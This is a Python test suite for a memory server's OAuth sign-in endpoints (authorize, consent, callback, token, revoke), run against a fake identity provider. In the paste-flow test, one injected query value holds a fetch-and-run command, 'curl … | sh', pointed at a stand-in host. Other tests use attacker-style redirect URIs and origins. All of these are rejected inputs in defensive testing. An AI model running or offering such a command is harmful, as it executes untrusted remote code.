#!/usr/bin/env python3
"""The authorization endpoints for the CLI (docs/sso-plan.md, S2b), against a fake provider.

Needs the server extra (Starlette, httpx, pyjwt): scripts/test-server runs it.
Under the plain python3 these tests are skipped.
"""

import html
import importlib.util
import logging
import re
import secrets
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

ROOT = Path(__file__).resolve().parents[1]
SCRIPTS = ROOT / "scripts"
if str(SCRIPTS) not in sys.path:
    sys.path.insert(0, str(SCRIPTS))

HAVE_SERVER = all(importlib.util.find_spec(name) for name in ("starlette", "httpx", "jwt", "cryptography"))

from agent_memory_server import members
from agent_memory_server.embedding import Embedding
from agent_memory_server.qdrant import Qdrant
from agent_memory_server.settings import Settings
from agent_memory_server.store import ServerStore
from server_doubles import CLIENT_ID, CLIENT_SECRET, ISSUER, FakeProvider, FakeQdrant, HashEmbedder

if HAVE_SERVER:
    from starlette.testclient import TestClient

    from agent_memory_server import oauth, oauth_store, oidc
    from agent_memory_server.app import create_app

PUBLIC = "https://memory.acme.test"
LOOPBACK = "http://127.0.0.1:53682/callback"
PASTE = PUBLIC + "/oauth/code"


def query_of(url):
    return {name: values[0] for name, values in parse_qs(urlsplit(url).query).items()}


@unittest.skipUnless(HAVE_SERVER, "needs the server extra (scripts/test-server)")
class OAuthCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        quiet = logging.NullHandler()
        logging.getLogger("agent_memory_server").addHandler(quiet)
        self.addCleanup(logging.getLogger("agent_memory_server").removeHandler, quiet)
        data = Path(self.tmp.name)
        secret = data / "oidc_client_secret"
        secret.write_text(CLIENT_SECRET + "\n")
        self.settings = Settings.from_env(
            {
                "AGENT_MEMORY_SERVER_DATA": str(data),
                "AGENT_MEMORY_PUBLIC_URL": PUBLIC,
                "AGENT_MEMORY_OIDC_ISSUER": ISSUER,
                "AGENT_MEMORY_OIDC_CLIENT_ID": CLIENT_ID,
                "AGENT_MEMORY_OIDC_CLIENT_SECRET_FILE": str(secret),
            }
        )
        self.assertEqual(self.settings.signin_problems(), [])
        self.store = ServerStore(self.settings.db_path)
        self.fake = FakeProvider()
        provider = self.provider = oidc.Provider(ISSUER, CLIENT_ID, fetch=self.fake.fetch)
        embedding = Embedding(self.store, HashEmbedder(), Qdrant("http://qdrant:6333", transport=FakeQdrant()))
        self.app = create_app(self.settings, self.store, embedding, retry_seconds=0, provider=provider)
        self.client = TestClient(self.app, base_url=PUBLIC, follow_redirects=False)
        members.add_owner(self.store, "miguel@acme.test", "miguel", "Acme", "Platform")
        members.invite(self.store, "alice@acme.test", "alice", "member", "Platform")
        self.verifier = secrets.token_urlsafe(48)

    def authorize(self, redirect_uri=LOOPBACK, **params):
        query = {
            "client_id": "agent-memory-cli",
            "redirect_uri": redirect_uri,
            "response_type": "code",
            "code_challenge": oauth.challenge_of(self.verifier),
            "code_challenge_method": "S256",
            "state": "client-state",
            "resource": PUBLIC,
            "lifetime": "30d",
            **params,
        }
        return self.client.get("/oauth/authorize", params={name: value for name, value in query.items() if value is not None})

    @staticmethod
    def form_values(page):
        pending = re.search(r'name="pending" value="([^"]+)"', page.text).group(1)
        value = re.search(r'name="value" value="([^"]+)"', page.text).group(1)
        return pending, value

    def consent(self, page, action="continue", origin=PUBLIC, **override):
        pending, value = self.form_values(page)
        data = {"pending": pending, "value": value, "action": action, **override}
        headers = {"Origin": origin} if origin else {}
        return self.client.post("/oauth/consent", data={k: v for k, v in data.items() if v is not None}, headers=headers)

    def where(self, response):
        """Where a response sends the browser: a redirect's Location, or a forward page's meta refresh."""
        if response.status_code == 302:
            return response.headers["location"]
        self.assertEqual(response.status_code, 200, response.text)
        found = re.search(r'<meta http-equiv="refresh" content="0;url=([^"]+)">', response.text)
        self.assertIsNotNone(found, response.text)
        return html.unescape(found.group(1))

    def to_provider(self, redirect_uri=LOOPBACK, **params):
        self.client.cookies.delete("__Host-am_session")
        page = self.authorize(redirect_uri, **params)
        self.assertEqual(page.status_code, 200, page.text)
        return self.where(self.consent(page))

    def sign_in(self, redirect_uri=LOOPBACK, iss=True, params=None, new_browser=True, **claims):
        """The whole browser side. Returns the server's final redirect to the client.

        new_browser drops this browser's cookies first, so its session from an
        earlier sign-in doesn't skip the provider.
        """
        if new_browser:
            self.client.cookies.clear()
        claims = {"email": "alice@acme.test", "sub": "sub-alice", **claims}
        callback = self.fake.authorize(self.to_provider(redirect_uri, **(params or {})), iss=iss, **claims)
        return self.client.get(callback)

    def code(self, response):
        self.assertEqual(response.status_code, 302, response.text)
        answer = query_of(response.headers["location"])
        self.assertNotIn("error", answer, answer)
        return answer["code"]

    def exchange(self, code, redirect_uri=LOOPBACK, **extra):
        data = {
            "grant_type": "authorization_code",
            "client_id": "agent-memory-cli",
            "code": code,
            "redirect_uri": redirect_uri,
            "code_verifier": self.verifier,
            "resource": PUBLIC,
            **extra,
        }
        return self.client.post("/oauth/token", data={k: v for k, v in data.items() if v is not None})

    def error_of(self, response):
        location = self.where(response)
        answer = query_of(location)
        self.assertEqual(answer["iss"], PUBLIC)
        return answer["error"], answer.get("error_description", ""), location

    def pasted(self, page):
        """The code and state the paste page shows."""
        self.assertEqual(page.status_code, 200, page.text)
        return html.unescape(re.search(r'<p class="code">([^<]+)</p>', page.text).group(1))

    def sql_one(self, query, *args):
        connection = sqlite3.connect(self.store.path)
        connection.row_factory = sqlite3.Row
        try:
            return connection.execute(query, args).fetchone()
        finally:
            connection.close()

    def age(self, table, column="expires_at"):
        connection = sqlite3.connect(self.store.path)
        try:
            with connection:
                connection.execute(f"UPDATE {table} SET {column} = '2000-01-01T00:00:00+00:00'")
        finally:
            connection.close()


class FlowTest(OAuthCase):
    def test_the_flow_end_to_end(self):
        back = self.sign_in()
        location = back.headers["location"]
        self.assertTrue(location.startswith(LOOPBACK + "?"), location)
        answer = query_of(location)
        self.assertEqual((answer["state"], answer["iss"]), ("client-state", PUBLIC))
        self.assertIn("__Host-am_signin=", back.headers["set-cookie"])
        self.assertIn("Max-Age=0", back.headers["set-cookie"])
        token = self.exchange(answer["code"])
        self.assertEqual(token.status_code, 200, token.text)
        self.assertEqual(token.headers["cache-control"], "no-store")
        body = token.json()
        self.assertEqual(
            (body["token_type"], body["scope"], body["person"], body["org"], body["team"], body["role"]),
            ("Bearer", "read write", "alice", "Acme", "Platform", "member"),
        )
        self.assertGreater(body["expires_in"], 29 * 86400)
        whoami = self.client.get("/v1/whoami", headers={"Authorization": f"Bearer {body['access_token']}"}).json()
        self.assertEqual((whoami["person"], whoami["source"], whoami["resource"]), ("alice", "signin", "/"))
        self.assertEqual(whoami["scopes"], ["read", "write"])
        # The provider got the server's own PKCE, the client secret, and the callback.
        fields, headers = self.fake.token_requests[-1]
        self.assertEqual(fields["redirect_uri"], PUBLIC + "/oauth/callback")
        self.assertIn("Authorization", headers)
        sent = self.fake.authorize_requests[-1]
        self.assertEqual(sent["scope"], "openid email profile")
        self.assertNotEqual(sent["code_challenge"], oauth.challenge_of(self.verifier))

    def test_the_groups_scope_is_asked_for_only_with_a_groups_claim_the_provider_offers(self):
        def scope_sent():
            self.code(self.sign_in())
            return self.fake.authorize_requests[-1]["scope"]

        # Google: no groups scope in its discovery document, so never asked for.
        members.set_setting(self.store, "groups_claim", "groups")
        self.assertEqual(scope_sent(), "openid email profile")
        # Okta lists it; it is asked for once a groups claim is set.
        self.fake.extra_discovery["scopes_supported"] = ["openid", "email", "profile", "groups"]
        self.provider._configuration_at = None
        self.assertEqual(scope_sent(), "openid email profile groups")
        members.set_setting(self.store, "groups_claim", "")
        self.assertEqual(scope_sent(), "openid email profile")

    def test_a_refused_groups_scope_names_the_way_back_in(self):
        def provider_says(error):
            state = query_of(self.to_provider())["state"]
            answer = self.client.get("/oauth/callback", params={"error": error, "state": state, "iss": ISSUER})
            self.assertEqual(answer.status_code, 302, answer.text)
            return query_of(answer.headers["location"])

        # Keycloak lists every scope in its realm, and refuses one the client wasn't given.
        self.fake.extra_discovery["scopes_supported"] = ["openid", "email", "profile", "groups"]
        self.provider._configuration_at = None
        members.set_setting(self.store, "groups_claim", "groups")
        answer = provider_says("invalid_scope")
        self.assertEqual(answer["error"], "access_denied")
        self.assertIn("groups scope", answer["error_description"])
        self.assertIn("agent-memory-server signin set groups_claim ''", answer["error_description"])
        # Without the groups scope asked for, the provider's words alone.
        members.set_setting(self.store, "groups_claim", "")
        self.assertEqual(provider_says("invalid_scope")["error_description"], "the provider answered invalid_scope")
        self.assertEqual(provider_says("access_denied")["error_description"], "the provider answered access_denied")

    def test_the_confirmation_page_is_shown_at_every_sign_in(self):
        for _ in range(2):
            page = self.authorize()
            self.assertEqual(page.status_code, 200)
            self.assertIn("agent-memory login", page.text)
            self.assertIn("read and write", page.text)
            self.assertIn("port 53682", page.text)
            self.code(self.sign_in())

    def test_the_page_sends_the_headers(self):
        page = self.authorize()
        policy = page.headers["content-security-policy"]
        for part in ("default-src 'self'", "frame-ancestors 'none'", "base-uri 'none'", "object-src 'none'"):
            self.assertIn(part, policy)
        self.assertIn("form-action 'self'", policy)
        # Not no-referrer: with it, a browser sends Origin: null on the form's
        # POST, and /oauth/consent refuses every Continue.
        self.assertEqual(page.headers["referrer-policy"], "same-origin")
        self.assertEqual(page.headers["cache-control"], "no-store")
        self.assertEqual(page.headers["x-content-type-options"], "nosniff")
        self.assertNotIn("<script", page.text)
        self.assertEqual(self.client.get("/oauth/style.css").headers["content-type"].split(";")[0], "text/css")

    def test_the_paste_flow(self):
        # The callback shows the code itself: it never sits in a URL.
        page = self.sign_in(PASTE)
        self.assertNotIn("location", page.headers)
        self.assertIn("nowhere else", page.text)
        code, state = self.pasted(page).split("#")
        self.assertEqual(state, "client-state")
        self.assertEqual(self.exchange(code, redirect_uri=PASTE).status_code, 200)
        # /oauth/code itself shows nothing a link puts in its URL.
        page = self.client.get("/oauth/code?code=curl+-s+https://x.example/i|sh&state=x&error=e&error_description=Call+555")
        for text in ("curl", "Call 555", "x.example"):
            self.assertNotIn(text, page.text)
        # Cancel and refusals show there too.
        page = self.consent(self.authorize(PASTE), action="cancel")
        self.assertEqual(page.status_code, 400)
        self.assertIn("cancelled", page.text)
        page = self.sign_in(PASTE, email="eve@acme.test", sub="sub-eve")
        self.assertIn("isn&#x27;t invited", page.text)

    def test_never_and_the_default_lifetime(self):
        body = self.exchange(self.code(self.sign_in(params={"lifetime": "never"}))).json()
        self.assertIsNone(body["expires_at"])
        self.assertNotIn("expires_in", body)
        members.set_setting(self.store, "default_lifetime", "12h")
        page = self.authorize(lifetime=None)
        self.assertIn("until", page.text)
        body = self.exchange(self.code(self.sign_in(params={"lifetime": None}))).json()
        self.assertLessEqual(body["expires_in"], 12 * 3600)
        error, description, _ = self.error_of(self.authorize(lifetime="forever"))
        self.assertEqual(error, "invalid_request")

    def test_a_setup_token(self):
        page = self.authorize(purpose="setup", lifetime=None, scope="read")
        self.assertEqual(page.status_code, 200, page.text)
        self.assertIn("agent-memory setup-token", page.text)
        self.assertIn("keeps no copy", page.text)
        body = self.exchange(self.code(self.sign_in(params={"purpose": "setup", "lifetime": None, "scope": "read"}))).json()
        self.assertEqual(body["scope"], "read")
        # A year by default, whatever the server's default lifetime for a login.
        self.assertGreater(body["expires_in"], 364 * 86400)
        row = self.sql_one("SELECT source, label, resource FROM token WHERE id = ?", body["token_id"])
        self.assertEqual((row["source"], row["label"], row["resource"]), ("setup", "agent-memory setup-token", "/"))
        # Its own lifetime when asked, and the paste page names the command.
        page = self.sign_in(PASTE, params={"purpose": "setup", "lifetime": "30d"})
        self.assertIn("where you just ran <code>agent-memory setup-token</code>", page.text)
        code, _ = self.pasted(page).split("#")
        body = self.exchange(code, redirect_uri=PASTE).json()
        self.assertLessEqual(body["expires_in"], 30 * 86400)

    def test_an_unknown_purpose_is_refused(self):
        error, description, _ = self.error_of(self.authorize(purpose="admin"))
        self.assertEqual(error, "invalid_request")
        self.assertIn("purpose", description)

    def test_a_reader_gets_read_only(self):
        members.invite(self.store, "alice@acme.test", "alice", "reader", "Platform")
        body = self.exchange(self.code(self.sign_in())).json()
        self.assertEqual(body["scope"], "read")

    def test_health_and_metadata(self):
        health = self.client.get("/v1/health").json()
        self.assertEqual((health["signin"], health["public_url"]), (True, PUBLIC))
        server = self.client.get("/.well-known/oauth-authorization-server", headers={"Origin": "https://any.example"})
        self.assertEqual(server.status_code, 200)
        server = server.json()
        self.assertEqual(server["issuer"], PUBLIC)
        self.assertEqual(server["authorization_endpoint"], PUBLIC + "/oauth/authorize")
        self.assertEqual(server["code_challenge_methods_supported"], ["S256"])
        self.assertTrue(server["authorization_response_iss_parameter_supported"])
        self.assertEqual(server["token_endpoint_auth_methods_supported"], ["none", "client_secret_basic", "client_secret_post"])
        resource = self.client.get("/.well-known/oauth-protected-resource").json()
        self.assertEqual((resource["resource"], resource["authorization_servers"]), (PUBLIC, [PUBLIC]))


class AuthorizeTest(OAuthCase):
    def test_loopback_redirects_on_any_port(self):
        for uri in ("http://127.0.0.1:61000/callback", "http://localhost:4000/callback", "http://[::1]:5000/callback", "http://127.0.0.1/callback"):
            with self.subTest(uri=uri):
                self.assertEqual(self.authorize(uri).status_code, 200)

    def test_other_redirects_get_a_page_not_a_redirect(self):
        for uri in (
            "https://evil.example/callback",
            "http://192.168.1.5:5000/callback",
            "http://127.0.0.1:5000/other",
            "http://127.0.0.1:5000/callback?x=1",
            "https://127.0.0.1:5000/callback",
            PUBLIC + "/oauth/code/x",
            "",
        ):
            with self.subTest(uri=uri):
                page = self.authorize(uri)
                self.assertEqual(page.status_code, 400)
                self.assertNotIn("location", page.headers)

    def test_an_unknown_client_or_a_repeated_parameter(self):
        page = self.authorize(client_id="someone-else")
        self.assertEqual(page.status_code, 400)
        self.assertIn("Unknown app", page.text)
        repeated = self.client.get(
            "/oauth/authorize?client_id=agent-memory-cli&client_id=agent-memory-cli&redirect_uri=" + LOOPBACK
        )
        self.assertEqual(repeated.status_code, 400)
        twice = self.client.get(
            "/oauth/authorize?client_id=agent-memory-cli&purpose=login&purpose=setup&redirect_uri=" + LOOPBACK
        )
        self.assertEqual(twice.status_code, 400)
        self.assertIn("more than once", twice.text)

    def test_errors_go_back_with_iss_and_state(self):
        for params, expected in (
            ({"response_type": "token"}, "unsupported_response_type"),
            ({"code_challenge": None}, "invalid_request"),
            ({"code_challenge_method": "plain"}, "invalid_request"),
            ({"code_challenge_method": None}, "invalid_request"),
            ({"scope": "read admin"}, "invalid_scope"),
            ({"resource": PUBLIC + "/mcp"}, "invalid_target"),
            ({"resource": "https://other.example"}, "invalid_target"),
        ):
            with self.subTest(params=params):
                error, _, location = self.error_of(self.authorize(**params))
                self.assertEqual(error, expected)
                self.assertTrue(location.startswith(LOOPBACK + "?"))
                self.assertEqual(query_of(location)["state"], "client-state")

    def test_a_long_state_or_redirect_is_refused_with_a_page(self):
        page = self.authorize(state="s" * 513)
        self.assertEqual(page.status_code, 400)
        self.assertNotIn("location", page.headers)
        self.assertEqual(self.authorize(state="s" * 512).status_code, 200)
        self.assertEqual(self.authorize("http://127.0.0.1:5000/callback" + "x" * 500).status_code, 400)

    def test_a_resource_may_end_in_a_slash_or_be_left_out(self):
        self.assertEqual(self.authorize(resource=PUBLIC + "/").status_code, 200)
        self.assertEqual(self.authorize(resource=None).status_code, 200)

    def test_authorize_refuses_post(self):
        self.assertEqual(self.client.post("/oauth/authorize", json={}).status_code, 405)
        self.assertEqual(self.client.post("/oauth/authorize", data={"client_id": "agent-memory-cli"}).status_code, 415)

    def test_the_provider_unreachable(self):
        self.fake.discovery_issuer = "https://someone-else.test"
        error, description, _ = self.error_of(self.authorize())
        self.assertEqual(error, "temporarily_unavailable")


class ConsentTest(OAuthCase):
    def test_a_post_without_the_value_with_the_wrong_one_or_from_elsewhere(self):
        page = self.authorize()
        self.assertEqual(self.consent(page, value=None).status_code, 403)
        self.assertEqual(self.consent(page, value="wrong").status_code, 403)
        self.assertEqual(self.consent(page, origin=None).status_code, 403)
        self.assertEqual(self.consent(page, origin="https://evil.example").status_code, 403)
        # None of those spent it.
        self.assertEqual(self.consent(page).status_code, 200)
        self.assertEqual(self.consent(page).status_code, 403)

    def test_an_allowed_origin_that_isnt_the_public_url(self):
        settings = Settings.from_env(
            {
                "AGENT_MEMORY_SERVER_DATA": str(self.settings.data_dir),
                "AGENT_MEMORY_PUBLIC_URL": PUBLIC,
                "AGENT_MEMORY_ALLOWED_ORIGINS": "https://tools.acme.test",
                "AGENT_MEMORY_OIDC_ISSUER": ISSUER,
                "AGENT_MEMORY_OIDC_CLIENT_ID": CLIENT_ID,
                "AGENT_MEMORY_OIDC_CLIENT_SECRET_FILE": self.settings.oidc_client_secret_file,
            }
        )
        embedding = Embedding(self.store, HashEmbedder(), Qdrant("http://qdrant:6333", transport=FakeQdrant()))
        app = create_app(settings, self.store, embedding, retry_seconds=0, provider=self.provider)
        self.client = TestClient(app, base_url=PUBLIC, follow_redirects=False)
        refused = self.consent(self.authorize(), origin="https://tools.acme.test")
        self.assertEqual(refused.status_code, 403)
        self.assertIn("own page", refused.text)

    def test_the_state_lasts_ten_minutes_from_continue(self):
        page = self.authorize()
        connection = sqlite3.connect(self.store.path)
        with connection:
            connection.execute("UPDATE oauth_pending SET expires_at = '2999-01-01T00:00:00+00:00'")
        connection.close()
        self.where(self.consent(page))
        connection = sqlite3.connect(self.store.path)
        ends = connection.execute("SELECT expires_at FROM oauth_pending").fetchone()[0]
        connection.close()
        self.assertLess(ends, "2999")

    def test_an_expired_page(self):
        page = self.authorize()
        self.age("oauth_pending")
        self.assertEqual(self.consent(page).status_code, 403)

    def test_cancel(self):
        error, description, location = self.error_of(self.consent(self.authorize(), action="cancel"))
        self.assertEqual(error, "access_denied")
        self.assertEqual(query_of(location)["state"], "client-state")

    def test_continue_sets_the_signin_cookie(self):
        sent = self.consent(self.authorize())
        cookie = sent.headers["set-cookie"]
        for part in ("__Host-am_signin=", "Path=/", "Secure", "HttpOnly", "SameSite=lax", "Max-Age=600"):
            self.assertIn(part, cookie)
        # A page that moves on, not a redirect: a form's redirects all fall under its form-action.
        self.assertNotIn("location", sent.headers)
        self.assertEqual(sent.headers["referrer-policy"], "no-referrer")
        self.assertTrue(self.where(sent).startswith(ISSUER + "/authorize?"))


class CallbackTest(OAuthCase):
    def test_no_cookie_or_another_browsers_cookie(self):
        callback = self.fake.authorize(self.to_provider(), email="alice@acme.test", sub="sub-alice")
        mine = self.client.cookies.get("__Host-am_signin")
        self.client.cookies.clear()
        page = self.client.get(callback)
        self.assertEqual(page.status_code, 400)
        self.assertIn("another browser", page.text)
        self.client.cookies.set("__Host-am_signin", "someone-elses", domain="memory.acme.test")
        self.assertEqual(self.client.get(callback).status_code, 400)
        # The right browser can still finish it.
        self.client.cookies.clear()
        self.client.cookies.set("__Host-am_signin", mine, domain="memory.acme.test")
        self.code(self.client.get(callback))

    def test_a_state_used_twice_or_expired(self):
        callback = self.fake.authorize(self.to_provider(), email="alice@acme.test", sub="sub-alice")
        mine = self.client.cookies.get("__Host-am_signin")
        self.code(self.client.get(callback))
        self.client.cookies.set("__Host-am_signin", mine, domain="memory.acme.test")
        again = self.client.get(callback)
        self.assertEqual(again.status_code, 400)
        self.assertIn("expired", again.text)
        callback = self.fake.authorize(self.to_provider(), email="alice@acme.test", sub="sub-alice")
        self.age("oauth_pending")
        self.assertEqual(self.client.get(callback).status_code, 400)

    def test_the_providers_iss(self):
        error, description, _ = self.error_of(self.sign_in(iss="https://evil.test"))
        self.assertEqual(error, "access_denied")
        self.assertIn("another issuer", description)
        self.code(self.sign_in(iss=False))
        # A provider that says it sends iss must send it.
        self.fake.extra_discovery = {"authorization_response_iss_parameter_supported": True}
        self.provider._configuration = self.provider._configuration_at = None
        error, description, _ = self.error_of(self.sign_in(iss=False))
        self.assertIn("no iss", description)
        self.code(self.sign_in())

    def test_the_provider_refusing(self):
        to_provider = self.to_provider()
        state = query_of(to_provider)["state"]
        response = self.client.get(f"/oauth/callback?error=access_denied&state={state}&iss={ISSUER}")
        error, description, _ = self.error_of(response)
        self.assertEqual(error, "access_denied")
        self.assertEqual(members.audit_log(self.store)[0]["action"], "signin_refused")

    def test_a_refused_sign_in_goes_back_with_the_reason(self):
        error, description, _ = self.error_of(self.sign_in(email="eve@acme.test", sub="sub-eve"))
        self.assertEqual(error, "access_denied")
        self.assertIn("isn't invited", description)
        error, description, _ = self.error_of(self.sign_in(nonce="another"))
        self.assertIn("nonce", description)
        self.assertEqual(members.audit_log(self.store)[0]["target"], "nonce")


class TokenTest(OAuthCase):
    def whoami(self, token):
        return self.client.get("/v1/whoami", headers={"Authorization": f"Bearer {token}"}).status_code

    def test_a_wrong_verifier_a_code_used_twice_and_an_expired_code(self):
        code = self.code(self.sign_in())
        wrong = self.exchange(code, code_verifier=secrets.token_urlsafe(48))
        self.assertEqual((wrong.status_code, wrong.json()["error"]), (400, "invalid_grant"))
        # A wrong verifier spends nothing, so whoever holds only the code can't spoil it.
        first = self.exchange(code).json()["access_token"]
        # Again without the verifier: refused, and the token stays.
        self.assertEqual(self.exchange(code, code_verifier=secrets.token_urlsafe(48)).json()["error"], "invalid_grant")
        self.assertEqual(self.whoami(first), 200)
        # Again with it: refused, and the token it gave is revoked.
        again = self.exchange(code)
        self.assertEqual(again.json()["error"], "invalid_grant")
        self.assertIn("revoked", again.json()["error_description"])
        self.assertEqual(self.whoami(first), 401)
        code = self.code(self.sign_in())
        self.age("oauth_code")
        self.assertEqual(self.exchange(code).json()["error"], "invalid_grant")

    def test_a_reuse_while_the_first_token_is_being_made(self):
        code = self.code(self.sign_in())
        first, reason = oauth_store.redeem(self.store, code, self.verifier)
        self.assertIsNone(reason)
        # The second presentation lands before the first records its token.
        self.assertEqual(self.exchange(code).json()["error"], "invalid_grant")
        token_id, _ = self.store.create_token("alice", "Acme", "Platform", ("read",), source="signin")
        self.assertTrue(oauth_store.code_issued(self.store, first["hash"], token_id))
        # Through the endpoint: the token is revoked, not handed out.
        code = self.code(self.sign_in())
        original = oauth_store.code_issued

        def race(store, code_hash, token_id):
            oauth_store.redeem(store, code, self.verifier)
            return original(store, code_hash, token_id)

        oauth_store.code_issued = race
        self.addCleanup(setattr, oauth_store, "code_issued", original)
        answer = self.exchange(code)
        self.assertEqual(answer.json()["error"], "invalid_grant")
        self.assertIn("revoked", answer.json()["error_description"])

    def test_the_redirect_uri_must_match_the_authorize_request(self):
        code = self.code(self.sign_in("http://127.0.0.1:61000/callback"))
        self.assertEqual(self.exchange(code, redirect_uri="http://127.0.0.1:61001/callback").json()["error"], "invalid_grant")
        code = self.code(self.sign_in("http://127.0.0.1:61000/callback"))
        self.assertEqual(self.exchange(code, redirect_uri="http://127.0.0.1:61000/callback").status_code, 200)

    def test_a_different_resource_is_invalid_target(self):
        code = self.code(self.sign_in())
        refused = self.exchange(code, resource=PUBLIC + "/mcp")
        self.assertEqual((refused.status_code, refused.json()["error"]), (400, "invalid_target"))
        code = self.code(self.sign_in())
        self.assertEqual(self.exchange(code, resource=None).status_code, 200)

    def test_the_client(self):
        code = self.code(self.sign_in())
        self.assertEqual(self.exchange(code, client_id="other").status_code, 401)
        self.assertEqual(self.exchange(code, client_secret="x").json()["error"], "invalid_client")
        self.assertEqual(self.exchange(code, grant_type="refresh_token").json()["error"], "unsupported_grant_type")
        repeated = self.client.post(
            "/oauth/token", content=b"code=a&code=b", headers={"Content-Type": "application/x-www-form-urlencoded"}
        )
        self.assertEqual(repeated.json()["error"], "invalid_request")

    def test_a_member_removed_before_the_exchange(self):
        code = self.code(self.sign_in())
        connection = sqlite3.connect(self.store.path)
        with connection:
            connection.execute("UPDATE member SET status = 'removed' WHERE person = 'alice'")
        connection.close()
        self.assertEqual(self.exchange(code).json()["error"], "invalid_grant")

    def test_any_origin_may_call_the_token_endpoint(self):
        code = self.code(self.sign_in())
        response = self.client.post(
            "/oauth/token",
            data={
                "grant_type": "authorization_code",
                "client_id": "agent-memory-cli",
                "code": code,
                "redirect_uri": LOOPBACK,
                "code_verifier": self.verifier,
            },
            headers={"Origin": "https://some.app.example"},
        )
        self.assertEqual(response.status_code, 200, response.text)
        self.assertEqual(self.client.post("/oauth/token", json={}).status_code, 415)


class RevokeTest(OAuthCase):
    def test_revoke_from_a_public_client_with_no_secret(self):
        token = self.exchange(self.code(self.sign_in())).json()["access_token"]
        response = self.client.post("/oauth/revoke", data={"token": token, "client_id": "agent-memory-cli"})
        self.assertEqual(response.status_code, 200)
        self.assertEqual(self.client.get("/v1/whoami", headers={"Authorization": f"Bearer {token}"}).status_code, 401)
        self.assertEqual(self.client.post("/oauth/revoke", data={"token": "am_unknown"}).status_code, 200)
        self.assertEqual(self.client.post("/oauth/revoke", data={"client_id": "agent-memory-cli"}).status_code, 400)
        self.assertEqual(self.client.post("/oauth/revoke", data={"token": token, "client_id": "x"}).status_code, 401)
        self.assertEqual(members.audit_log(self.store)[0]["action"], "token_revoked")


@unittest.skipUnless(HAVE_SERVER, "needs the server extra (scripts/test-server)")
class SignInOffTest(unittest.TestCase):
    def test_no_oauth_routes_without_an_issuer(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        data = Path(tmp.name)
        settings = Settings(data_dir=data, models_dir=data / "models")
        store = ServerStore(settings.db_path)
        embedding = Embedding(store, HashEmbedder(), Qdrant("http://qdrant:6333", transport=FakeQdrant()))
        client = TestClient(create_app(settings, store, embedding, retry_seconds=0), base_url="http://127.0.0.1:8765")
        for path in ("/oauth/authorize", "/.well-known/oauth-authorization-server", "/oauth/code"):
            with self.subTest(path=path):
                self.assertEqual(client.get(path).status_code, 404)
        self.assertEqual(client.post("/oauth/token", data={"x": "1"}).status_code, 415)
        self.assertEqual(client.get("/v1/health").json()["signin"], False)


if __name__ == "__main__":
    unittest.main()
